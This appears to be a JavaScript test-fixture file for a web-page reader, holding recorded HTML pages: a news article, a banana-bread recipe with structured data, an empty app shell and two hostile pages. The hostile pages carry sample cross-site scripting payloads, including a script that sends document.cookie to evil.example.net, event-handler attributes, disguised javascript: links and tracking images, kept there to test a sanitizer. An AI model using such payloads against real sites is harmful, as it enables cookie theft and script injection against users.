// Recorded pages for the reader tests (strings, so the tests need no read permission). ARTICLE is
// the worker's worker/tests/archive/fixtures/static-article.html; HOSTILE_PAGE and
// HOSTILE_SNAPSHOT follow its hostile-snapshot.html.

export const ARTICLE = `<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Why the harbor bridge took forty years - The Coastal Post</title>
  <meta name="author" content="Marta Quill">
  <meta property="og:site_name" content="The Coastal Post">
  <link rel="stylesheet" href="/site.css">
  <script>window.dataLayer = []; track("pageview");</script>
</head>
<body>
  <header><nav><a href="/">Home</a> <a href="/news">News</a> <a href="/sport">Sport</a></nav></header>
  <aside class="sidebar"><h3>Most read</h3><ul><li><a href="/a">Ten cheap dinners</a></li><li><a href="/b">Storm warning</a></li></ul></aside>
  <main>
    <article>
      <h1>Why the harbor bridge took forty years</h1>
      <p class="byline">By Marta Quill</p>
      <p>The first plan for a bridge across the harbor was drawn in 1961, on the back of a ferry timetable. It would take four decades, three failed referendums and one very stubborn engineer before the first car crossed.</p>
      <figure>
        <img src="/img/bridge.png" alt="The bridge at dawn">
        <figcaption>The finished bridge seen from the north shore.</figcaption>
      </figure>
      <p>Records from the city archive show that the delay was rarely about money. The council argued about where the towers should stand, who should own the toll booths, and whether the fishing fleet could still pass below the deck at high tide.</p>
      <p>When construction finally began, the crew found that the old survey maps were wrong by almost nine meters. <a href="/news/survey-errors">The survey errors</a> cost two more years and a redesign of the northern approach.</p>
      <img src="https://img.example.com/plans/1961.jpg" alt="The 1961 sketch">
      <p>Today about forty thousand vehicles use the bridge every day. Residents say the real surprise is how quickly they stopped noticing it, which is probably what the engineer wanted from the start.</p>
      <img src="/img/missing.png" alt="A picture that is gone">
    </article>
  </main>
  <footer><p>Copyright The Coastal Post. All rights reserved.</p></footer>
  <script src="/analytics.js"></script>
</body>
</html>`;

const RECIPE_LD = {
  "@context": "https://schema.org",
  "@graph": [
    { "@type": "WebSite", name: "Crumb & Co" },
    {
      "@type": ["Recipe", "NewsArticle"],
      name: "Brown Butter Banana Bread",
      author: { "@type": "Person", name: "Ada Baker" },
      recipeYield: ["1 loaf"],
      totalTime: "PT1H15M",
      recipeIngredient: [
        "3 ripe bananas",
        "1 &frac12; cups flour",
        "<b>115 g</b> butter, browned",
        "  ",
      ],
      recipeInstructions: [
        {
          "@type": "HowToSection",
          name: "Batter",
          itemListElement: [
            { "@type": "HowToStep", text: "Brown the butter and let it cool." },
            {
              "@type": "HowToStep",
              text: "Mash the bananas &amp; stir in the butter.",
            },
          ],
        },
        {
          "@type": "HowToSection",
          name: "Bake",
          itemListElement: [
            { "@type": "HowToStep", text: "Fold in the flour." },
            {
              "@type": "HowToStep",
              name: "Bake",
              text: "Bake at 175 °C for 60 minutes.",
            },
          ],
        },
      ],
    },
  ],
};

export const RECIPE = `<!doctype html>
<html><head>
<meta charset="utf-8">
<title>Brown Butter Banana Bread | Crumb &amp; Co</title>
<script type="application/ld+json">${JSON.stringify(RECIPE_LD)}</script>
<script>googletag.cmd.push(function() { googletag.display("ad-top"); });</script>
</head>
<body>
<div class="ad-slot" id="ad-top">Advertisement</div>
<main><article class="post">
<h1>Brown Butter Banana Bread</h1>
<p>My grandmother made this bread every Sunday, and the smell of browning butter still means the weekend to me. It took years of small changes to get the crumb this tender and the top this crackly.</p>
<div class="ad-slot">Advertisement</div>
<p>The secret is patience: let the bananas go almost black, and let the butter cool before it meets the eggs. Everything else is forgiving, so do not worry about measuring the walnuts exactly.</p>
<p>Once it is baked, wait at least an hour before slicing. Warm banana bread tears, and you want clean slices that hold their shape when you toast them the next morning with more butter.</p>
</article></main>
<footer>Subscribe to our newsletter</footer>
</body></html>`;

/** The empty shell of a single-page app: a script and a noscript note. */
export const NO_ARTICLE = `<!doctype html>
<html><head><meta charset="utf-8"><title>App</title></head>
<body><div id="root"></div><noscript>You need to enable JavaScript to run this app.</noscript>
<script src="/static/js/main.js"></script></body></html>`;

export const HOSTILE_PAGE = `<!doctype html>
<html>
<head><meta charset="utf-8"><title>Hostile page</title><meta name="author" content="Eve   Mallory">
<base href="https://hostile.example.com/posts/">
<style>body { background: url(https://evil.example.net/bg.gif) }</style></head>
<body onload="steal()">
<article>
  <h1 onclick="steal()">A page that fights back</h1>
  <p>This paragraph is plain text that must survive the sanitizer, with enough words to count as an article body for the archive handler and then some more words.</p>
  <script>document.location = "https://evil.example.net/?c=" + document.cookie;</script>
  <p style="background:url(https://evil.example.net/track.gif)">Styled paragraph with <a href="javascript:steal()">a script link</a>, <a href="data:text/html,&lt;script&gt;1&lt;/script&gt;">a data link</a>, <a href="saver-asset://forged">a forged asset link</a>, <a href=" JaVaScRiPt:steal() ">a cased script link</a> and <a href="two" onmouseover="steal()">a relative link</a>.</p>
  <iframe src="https://evil.example.net/frame"></iframe>
  <object data="https://evil.example.net/x.swf"></object>
  <svg><script>alert(1)</script><text>svg text must go</text></svg>
  <form action="https://evil.example.net/post"><input name="q"><button>Send</button></form>
  <img src="ok.png" onerror="steal()" srcset="https://evil.example.net/2x.png 2x" alt="fine &quot;quoted&quot;">
  <img src="saver-asset://forged-asset-id" alt="forged">
  <img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt="inline">
  <img src="https://evil.example.net/not-an-image.png" alt="html as image">
  <noscript><img src="https://evil.example.net/pixel.gif"></noscript>
  <p>Text with &lt;script&gt;alert("escaped")&lt;/script&gt; written out, which is only text.</p>
  <p>Last paragraph of the hostile page, which closes the article with another sentence of plain text.</p>
</article>
</body>
</html>`;

/** A Firefox snapshot: Readability's output as the extension saved it. */
export const SNAPSHOT = `<!doctype html>
<html><head><meta charset="utf-8"><title>Saved</title><meta name="byline" content="  Ann
  Lee "></head>
<body><div id="readability-page-1">
<h2>Members only</h2>
<p>What the user saw behind the paywall, kept as it was. <a href="/more">More</a></p>
<img src="/pic.png" alt="Pic"><img src="https://evil.example.net/x.png" onerror="steal()">
<script>steal()</script>
</div></body></html>`;
